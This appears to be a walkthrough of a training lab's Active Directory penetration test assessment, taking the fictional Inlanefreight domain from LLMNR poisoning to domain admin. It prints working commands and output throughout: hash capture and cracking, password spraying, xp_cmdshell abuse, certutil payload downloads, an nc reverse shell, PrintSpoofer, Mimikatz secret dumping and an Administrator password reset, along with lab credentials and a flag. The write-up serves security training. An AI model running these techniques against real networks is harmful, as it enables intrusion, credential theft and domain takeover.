## Task

Our client Inlanefreight has contracted us again to perform a full-scope internal penetration test. The client is looking to find and remediate as many flaws as possible before going through a merger & acquisition process. The new CISO is particularly worried about more nuanced AD security flaws that may have gone unnoticed during previous penetration tests. The client is not concerned about stealth/evasive tactics and has also provided us with a Parrot Linux VM within the internal network to get the best possible coverage of all angles of the network and the Active Directory environment. Connect to the internal attack host via SSH (you can also connect to it using `xfreerdp` as shown in the beginning of this module) and begin looking for a foothold into the domain. Once you have a foothold, enumerate the domain and look for flaws that can be utilized to move laterally, escalate privileges, and achieve domain compromise.

Apply what you learned in this module to compromise the domain and answer the questions below to complete part II of the skills assessment.

> SSH to 10.129.69.100 (ACADEMY-EA-PAR01-SA2), with user "htb-student" and password "HTB_@cademy_stdnt!"

---

## Attack Summary

|Step|Vector|Outcome|
|---|---|---|
|1|SSH to the internal Parrot attack host|Shell access as `htb-student`|
|2|LLMNR/NBT-NS poisoning with Responder|Captured NetNTLMv2 hash for `AB920`|
|3|Hashcat cracking|`AB920:weasal`|
|4|Host discovery and SMB/user enumeration|Found DC01, MS01, SQL01; dumped domain usernames|
|5|Password spraying with Kerbrute|`BR086:Welcome1`|
|6|SMB read access with `br086`|`web.config` with SQL creds `netdb:D@ta_bAse_adm1n!`|
|7|MSSQL login + `xp_cmdshell`|Command execution as `nt service\mssql$sqlexpress`|
|8|SeImpersonatePrivilege abuse (PrintSpoofer)|SYSTEM shell on SQL01|
|9|Mimikatz `lsadump::secrets` on SQL01|`mssqlsvc:Sup3rS3cur3maY5ql$3rverE` (local admin on MS01)|
|10|Evil-WinRM to MS01 + Inveigh poisoning|Captured NetNTLMv2 hash for `CT059`|
|11|Hashcat cracking|`CT059:charlie1`|
|12|BloodHound: `ct059` has `GenericAll` on `Administrator`|Password reset for `Administrator`|
|13|Evil-WinRM to DC01 as `Administrator`|Domain compromise, flag retrieved|

---

## Initial Access to the Attack Host

```bash
ssh htb-student@10.129.69.100
```

```
The authenticity of host '10.129.69.100 (10.129.69.100)' can't be established.
ED25519 key fingerprint is: SHA256:V725mj/gY+cKN6lWeODp9siHpvL9GMNLqiuvihxvP+8
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
htb-student@10.129.69.100's password: 
Linux skills-par01 5.15.0-15parrot1-amd64 #1 SMP Debian 5.15.15-15parrot2 (2022-02-15) x86_64
```

SSH access is obtained on the internal Parrot Linux host using the provided credentials (`htb-student:HTB_@cademy_stdnt!`).

### Network Interfaces

```bash
ifconfig
```

```
docker0: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        inet 172.17.0.1  netmask 255.255.0.0  broadcast 172.17.255.255

ens192: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.129.69.100  netmask 255.255.0.0  broadcast 10.129.255.255

ens224: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 172.16.7.240  netmask 255.255.254.0  broadcast 172.16.7.255

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
```

`ens224` (172.16.7.240) sits on the internal AD network range, `172.16.7.0/23`.

---

## LLMNR/NBT-NS Poisoning

```bash
sudo responder -I ens224
```

```
[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    DNS/MDNS                   [ON]

[+] Generic Options:
    Responder NIC              [ens224]
    Responder IP               [172.16.7.240]

[+] Listening for events...
[*] [LLMNR]  Poisoned answer sent to 172.16.7.3 for name INLANEFRIGHT
[*] [MDNS] Poisoned answer sent to 172.16.7.3      for name INLANEFRIGHT.LOCAL
[*] Skipping previously captured hash for INLANEFREIGHT\AB920
```

```bash
cat /usr/share/responder/logs/*.txt
```

```
AB920::INLANEFREIGHT:0c6498a2a4acd121:FC356D6ADC6D88DF90AC4AE7C5A81948:0101000000000000...
```

A NetNTLMv2 hash is captured for the domain user `AB920` via LLMNR poisoning.

### Cracking the Hash

```bash
hashcat -m 5600 ab920.hash /usr/share/wordlists/rockyou.txt
```

```
AB920::INLANEFREIGHT:7c276091d2b30628:f4840f0379aa7fa7046d3404c973de79:...:weasal

Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

The hash cracks to `AB920:weasal`.

---

## Host and Service Discovery

```bash
fping -asgq 172.16.7.0/24
```

```
172.16.7.3
172.16.7.50
172.16.7.60
172.16.7.240

     254 targets
       4 alive
     250 unreachable
```

Three Windows hosts are live besides the attack box: `172.16.7.3`, `172.16.7.50`, `172.16.7.60`.

```bash
nmap -sC -sV 172.16.7.3
```

```
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: INLANEFREIGHT.LOCAL0.)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP
3269/tcp open  tcpwrapped
Service Info: Host: DC01; OS: Windows

Host script results:
|_nbstat: NetBIOS name: DC01, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:8a:dd:41 (VMware)
```

`172.16.7.3` is the domain controller `DC01`.

```bash
nmap -sC -sV 172.16.7.50
```

```
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=MS01.INLANEFREIGHT.LOCAL
| rdp-ntlm-info: 
|   NetBIOS_Computer_Name: MS01
|   DNS_Computer_Name: MS01.INLANEFREIGHT.LOCAL
|_nbstat: NetBIOS name: MS01, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:8a:71:dd (VMware)
```

`172.16.7.50` is `MS01`.

```bash
nmap -sC -sV 172.16.7.60
```

```
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
1433/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ms-sql-ntlm-info: 
|   NetBIOS_Computer_Name: SQL01
|   DNS_Computer_Name: SQL01.INLANEFREIGHT.LOCAL
| ms-sql-info: 
|   172.16.7.60\SQLEXPRESS: 
|     Instance name: SQLEXPRESS
|_nbstat: NetBIOS name: SQL01, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:8a:f1:9a (VMware)
```

`172.16.7.60` is `SQL01`, running MSSQL Server 2019 on the `SQLEXPRESS` instance.

---

## SMB and Domain User Enumeration

```bash
crackmapexec smb 172.16.7.3 -u ab920 -p weasal --shares
```

```
SMB         172.16.7.3      445    DC01             [+] INLANEFREIGHT.LOCAL\ab920:weasal 
SMB         172.16.7.3      445    DC01             Share           Permissions     Remark
SMB         172.16.7.3      445    DC01             Department Shares READ            Share for department users
SMB         172.16.7.3      445    DC01             NETLOGON        READ            Logon server share 
SMB         172.16.7.3      445    DC01             SYSVOL          READ            Logon server share 
```

`ab920:weasal` has read access to `Department Shares`, but only empty department folders are visible at this point.

```bash
crackmapexec smb 172.16.7.3 -u ab920 -p weasal --users | tee -a usernames.txt
```

```
SMB         172.16.7.3      445    DC01             INLANEFREIGHT.LOCAL\Administrator
SMB         172.16.7.3      445    DC01             INLANEFREIGHT.LOCAL\Guest
```

```bash
grep -oP 'INLANEFREIGHT\.LOCAL\\\K\S+' usernames.txt > usernames2.txt
```

A list of domain usernames is extracted for password spraying.

---

## Password Spraying

```bash
kerbrute passwordspray -d INLANEFREIGHT.LOCAL --dc 172.16.7.3 usernames2.txt Welcome1
```

```
2026/11/30 08:31:26 >  [+] VALID LOGIN:  BR086@INLANEFREIGHT.LOCAL:Welcome1
2026/11/30 08:31:26 >  Done! Tested 2902 logins (1 successes) in 13.672 seconds
```

The common password `Welcome1` is valid for `BR086`.

---

## Credential Disclosure via SMB (br086)

```bash
crackmapexec smb 172.16.7.3 -u br086 -p Welcome1 --shares
```

```
SMB         172.16.7.3      445    DC01             [+] INLANEFREIGHT.LOCAL\br086:Welcome1 
SMB         172.16.7.3      445    DC01             Share           Permissions     Remark
SMB         172.16.7.3      445    DC01             Department Shares READ            Share for department users
```

```bash
smbmap -u br086 -p Welcome1 -H 172.16.7.3 -R "Department Shares"
```

```
.\Department Shares\IT\Private\*
dr--r--r--                0 Fri Apr  1 11:04:56 2022    Development
.\Department Shares\IT\Private\Development\*
fr--r--r--             1203 Fri Apr  1 11:05:02 2022    web.config
```

With `br086`, the `Private` subfolders become visible, including `IT\Private\Development\web.config`.

```bash
smbclient -U 'INLANEFREIGHT.LOCAL\br086' '//172.16.7.3/Department Shares' --password='Welcome1'
```

```
smb: \> cd it
smb: \it\> cd private
smb: \it\private\> cd development
smb: \it\private\development\> get web.config
getting file \it\private\development\web.config of size 1203 as web.config
```

```bash
cat web.config
```

```xml
<connectionStrings>
    <add name="ConString" connectionString="Environment.GetEnvironmentVariable("computername")+'\SQLEXPRESS';Initial Catalog=Northwind;User ID=netdb;Password=D@ta_bAse_adm1n!"/>
</connectionStrings>
```

The connection string discloses SQL credentials: `netdb:D@ta_bAse_adm1n!`.

---

## MSSQL Access and Command Execution

```bash
impacket-mssqlclient netdb:'D@ta_bAse_adm1n!'@172.16.7.60
```

```
[*] Encryption required, switching to TLS
[*] INFO(SQL01\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] ACK: Result: 1 - Microsoft SQL Server (150 7208) 
SQL> 
```

Login to the `SQL01\SQLEXPRESS` instance succeeds as `netdb`.

### Enabling xp_cmdshell

```sql
EXECUTE sp_configure 'show advanced options', 1;
RECONFIGURE;
EXECUTE sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
exec xp_cmdshell 'whoami /all'
```

```
User Name                   SID
=========================== ===============================================================
nt service\mssql$sqlexpress S-1-5-80-3880006512-4290199581-1648723128-3569869737-3631323133

PRIVILEGES INFORMATION
Privilege Name                Description                               State
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
```

Command execution is achieved as `nt service\mssql$sqlexpress`, which holds `SeImpersonatePrivilege`.

---

## Privilege Escalation on SQL01 (PrintSpoofer)

Tools are hosted on Kali and downloaded onto SQL01 via `xp_cmdshell`:

```bash
python3 -m http.server 8000
```

```sql
exec xp_cmdshell 'certutil.exe -urlcache -split -f http://172.16.7.240:8000/PrintSpoofer64.exe c:\users\public\PrintSpoofer64.exe'
exec xp_cmdshell 'certutil.exe -urlcache -split -f http://172.16.7.240:8000/nc64.exe c:\users\public\nc64.exe'
```

```
CertUtil: -URLCache command completed successfully.
```

A listener is started and PrintSpoofer is triggered to abuse `SeImpersonatePrivilege`:

```bash
nc -lvnp 9001
```

```sql
exec xp_cmdshell 'c:\users\public\PrintSpoofer64.exe -c "c:\users\public\nc64.exe 172.16.7.240 9001 -e cmd"'
```

```
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
```

```
connect to [172.16.7.240] from (UNKNOWN) [172.16.7.60] 51486
Microsoft Windows [Version 10.0.17763.2628]

C:\Windows\system32>whoami
nt authority\system
```

A SYSTEM shell is obtained on `SQL01`.

---

## Credential Harvesting on SQL01

```bash
dir c:\users
```

```
Directory of c:\users
Administrator
administrator.INLANEFREIGHT
lab_adm
mssqlsvc
Public
```

Mimikatz is uploaded the same way (via `certutil` from the xp_cmdshell / nc session) and run:

```powershell
.\mimikatz.exe
privilege::debug
lsadump::secrets
```

```
Domain : SQL01
Secret  : DefaultPassword
cur/text: Sup3rS3cur3maY5ql$3rverE
```

The `DefaultPassword` LSA secret matches the `mssqlsvc` account: `mssqlsvc:Sup3rS3cur3maY5ql$3rverE`.

---

## BloodHound Enumeration

```bash
sudo bloodhound-ce-python -u 'mssqlsvc' -p 'Sup3rS3cur3maY5ql$3rverE' -ns 172.16.7.3 -d inlanefreight.local -c all --zip
```

BloodHound data shows `mssqlsvc` is a local administrator on `MS01`.

![](./screens/1.png)

---

## Lateral Movement to MS01 and Inveigh Poisoning

```bash
evil-winrm -i 172.16.7.50 -u mssqlsvc -p 'Sup3rS3cur3maY5ql$3rverE'
```

```
*Evil-WinRM* PS C:\Users\mssqlsvc\Documents>
```

`Inveigh.ps1` is uploaded and used to poison LLMNR/NBNS from inside the internal network as a local admin:

```powershell
upload Inveigh.ps1
import-module .\Inveigh.ps1
Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
```

```powershell
Get-Content C:\Users\mssqlsvc\Documents\Inveigh-NTLMv2.txt
```

```
CT059::INLANEFREIGHT:A1134D3FAE3A5F3D:F0E3C5F8E1C046C75E11616A93D5288C:0101000000000000...
AB920::INLANEFREIGHT:49A47D500288B2B4:6DBA51A454A236BE45BE09E8FF1463C9:0101000000000000...
```

A NetNTLMv2 hash is captured for `CT059`.

### Cracking the Hash

```bash
hashcat -m 5600 ct059.hash /usr/share/wordlists/rockyou.txt
```

```
CT059::INLANEFREIGHT:a1134d3fae3a5f3d:f0e3c5f8e1c046c75e11616a93d5288c:...:charlie1

Status...........: Cracked
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

The hash cracks to `CT059:charlie1`.

---

## ACL Abuse: GenericAll on Administrator

BloodHound shows `ct059` holds `GenericAll` over the `Administrator` account.

![](./screens/2.png)

The right is abused to reset the `Administrator` password without knowing the current one:

```bash
net rpc password "Administrator" "newPassword2022!" -U "INLANEFREIGHT.LOCAL"/"ct059"%"charlie1" -S "DC01"
```

```bash
crackmapexec smb 172.16.7.3 -u Administrator -p 'newPassword2022!'
```

```
SMB         172.16.7.3      445    DC01             [+] INLANEFREIGHT.LOCAL\Administrator:newPassword2022! (Pwn3d!)
```

---

## Domain Admin Access

```bash
evil-winrm -u Administrator -p 'newPassword2022!' -i DC01
```

```
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
inlanefreight\administrator
```

```powershell
cd c:\users\administrator\desktop
cat flag.txt
```

**Flag:**

```
acLs_f0r_th3_w1n!
```